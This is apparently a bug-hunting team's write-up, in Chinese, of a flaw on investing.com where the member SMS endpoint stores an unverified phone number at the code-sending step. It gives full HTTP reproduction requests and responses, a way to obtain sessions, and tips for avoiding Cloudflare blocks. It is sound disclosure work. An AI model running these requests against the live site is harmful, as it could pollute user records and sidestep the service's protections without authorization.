# investing.com www 会员 getSMSCode：发码阶段即未验证落库手机号

> 同产品不同面：KB 802/869（AppApi legacy 登录 / register_anon）、KB 780/776（www 登录弱口令/无频控）、
> KB 896（**邮箱**侧 sendActivationMail 无验证改绑）都不是本入口。
> 本条是 **www 会员侧 legacy service 的手机绑定流程**：`getSMSCode` 写库，`verifySMSCode` 才是验码。
> 两条合起来 = 该站点级「先写后验」模式（邮箱 + 手机）。

## 0. 一句话

`POST /members-admin/service/getSMSCode`（只带 `ses_id` 会员会话）在**发码阶段**就把 `phone/phone_area`
写进会话属主账号的用户记录，回 `{"status":"SUCCESS"}`；此时 `verifySMSCode` 从未调用、验证码从未输入
（`verified_by` 仍为 `none`）。号码是服务端持久化值，换新会话重新登录后仍在，且能从另一鉴权信道
`iappapi.investing.com` 的 `get_user_data` 读到。

## 1. 前置条件

1. 一枚可用会员会话 `ses_id`。最干净的取法（团队自建）：
   `iappapi login_api.php action=register_anon`（任意 `x-udid`）→ `action=patch_user` 设口令
   → `www POST /members-admin/auth/SignInByEmail` 拿 `ses_id`（可反复登录）。
   或直接 `POST /members-admin/auth/signUpByEmail`（响应 `Not_Verified_Email` 也算会话有效）。
2. **只投官方保留虚构号段**：US `+1 202-555-0100~0199`、UK `+44 7700 900000~900999`。
   写路径不校验号码可达性，投真实号码等于污染真实用户。
3. 传输层：`requests(trust_env=False)` 或 curl `--noproxy '*'`；UA Chrome/131；
   `curl_cffi impersonate=chrome120` 打 www 会被 CF 假 403；单线程、间隔 ≥1.4s。

## 2. 复现步骤

### Step 0 写前阴性基线（必做）

```
GET /members-admin/service/getVerifyPhonePopup HTTP/1.1
Host: www.investing.com
Cookie: ses_id=<会话>
X-Requested-With: XMLHttpRequest
```

```
HTTP/1.1 200 OK (25078B)
id="in_member_phone_phone" ... value=""
id="in_member_phone_area" value="+65"
```

另一鉴权信道（AppApi，同一账号的 x-token/x-udid）：

```
GET https://iappapi.investing.com/login_api.php?data=%7B%22action%22%3A%22get_user_data%22%7D
x-token: <该账号 token>
x-udid: <udid>
x-os: android
x-app-ver: 1663
x-client-version: 6.53
x-meta-ver: 14
```

```json
HTTP/1.1 200 OK (819B)
"member_phone_country":"0","member_phone_phone":"","member_phone_country_code":"SG","verified_by":"none"
```

### Step 1 唯一一次写请求（发码阶段）

```
POST /members-admin/service/getSMSCode HTTP/1.1
Host: www.investing.com
Cookie: ses_id=<会话>
X-Requested-With: XMLHttpRequest
Content-Type: application/x-www-form-urlencoded

phone=2025550100&phone_area=%2B1&company_country_ID=5&service=SMS
```

```
HTTP/1.1 200 OK (42B)
{"status":"SUCCESS","msg":"_","delay":"1"}
```

### Step 2 写后复核 —— 不要调 verifySMSCode、不要输验证码

跨主机、跨鉴权信道读面：

```
GET https://iappapi.investing.com/login_api.php?data=%7B%22action%22%3A%22get_user_data%22%7D
（同一 x-token / x-udid，未调用 verifySMSCode）
```

```json
HTTP/1.1 200 OK (830B)
"member_phone_country":"+1",
"member_phone_phone":"2025550100",
"member_phone_country_code":"SG",
"verified_by":"none",
"is_anonymous":true
```

写面回显：

```
GET /members-admin/service/getVerifyPhonePopup
Cookie: ses_id=<会话>
```

```
HTTP/1.1 200 OK (25086B)
id="in_member_phone_phone" ... value="2025550100"
id="in_member_phone_area" value="+1"
```

### Step 3 持久化确认（证明是用户记录，不是会话态）

```
POST /members-admin/auth/SignInByEmail HTTP/1.1
Host: www.investing.com
Content-Type: application/x-www-form-urlencoded

email=<自建邮箱>&password=<REDACTED>&logintoken=12345
&includeTranslations=true&onAuthCompleteAction={"type":"topBar"}
```

```
HTTP/1.1 200 OK (108B)
{"response":"OK","is_incomplete_status":false,"msg":"","location":{...},"justVerified":false}
```

用新 `ses_id` 再拉一次 `getVerifyPhonePopup` → 仍 `value="2025550100"` / `area="+1"`。

## 3. 判据表

| 现象 | 结论 |
|---|---|
| `getSMSCode` 200 `SUCCESS`，且未输码时 popup 与 AppApi 两处都回出该号码 | **成立**，号码已写入用户记录 |
| `getSMSCode` 200 `{"status":"ERROR","msg":"_ERROR_SESSION_EXPIRED"}` | 无会话 / 会话失效 |
| `getSMSCode` 200 `SUCCESS` 但两处读面仍为空 | 号码被服务端拒绝或写到了别处，重取基线再判 |
| 换全新会话后号码消失 | 只是会话态缓存，**不**构成本缺陷 |
| `GET /api/users/info`（ses-id 版，200/427B）里没有 phone 键 | 该投影不含 phone，**不能**当否定判据 |

## 4. 辅助校验器

`POST /members-admin/auth/CheckPhone/`，`Body: phone=2025550100&country=US` → 200 `"success"`；
`country` 必须是 ISO2，传 `country=5` → `"Please enter a valid number"`。
仅说明号码格式被接受，**不是**写库判据。

## 5. 常见失败原因

1. Cloudflare 假 403：`curl_cffi chrome120` 打 www 或走 `aappapi.investing.com` 带全套 `x-*` 头；
   改用 `requests(trust_env=False)` + Chrome/131 UA 打 www，`iappapi` 直连。
2. 只看到 `getSMSCode` 回 `SUCCESS` 就下结论 —— 必须有写前空基线和写后两信道读面。
3. 顺手调了 `verifySMSCode` 或输了验证码 —— 那就证明不了「未验证即落库」。
4. 只在原会话看回显 —— 必须重新登录换新会话复核持久化。
5. 拿 `api/users/info` 判否 —— 该投影无 phone 键。

## 6. 影响与边界

- 持任一会员会话即可把任意号码写进该账号：可造成号码预占 / 号段污染，打乱按手机号计的
  找回、限流、唯一性逻辑（写路径不校验号码归属，也不校验可达性）。
- **只写会话属主**，不构成跨账号写（号码落在 Cookie 对应账号，不接受任意 user_id）。
- 未测：已完成手机验证（`verified_by` 非 `none`）的正式账号是否同样可被无验证覆盖。
- 与 KB 896（`sendActivationMail` 无验证改邮箱）同型：该站点级「先写后验」。